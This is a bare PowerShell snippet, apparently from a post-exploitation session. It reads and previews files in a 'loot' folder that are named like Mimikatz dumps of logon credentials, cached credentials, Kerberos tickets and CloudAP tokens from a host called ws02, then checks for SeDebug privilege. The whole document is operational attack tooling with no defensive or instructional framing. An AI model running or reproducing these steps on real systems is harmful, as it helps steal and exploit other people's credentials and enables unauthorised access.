$ErrorActionPreference='Continue'
foreach($f in 'logon','cache','tickets','cloudap'){ "=== $f SZ=" + (Get-Item "C:\Temp\loot\ws02\mimi\$f.txt" -EA 0).Length; Get-Content "C:\Temp\loot\ws02\mimi\$f.txt" -EA 0 | Select -First 12 }
"=== WHOAMI"; whoami /priv | Select-String 'SeDebug'
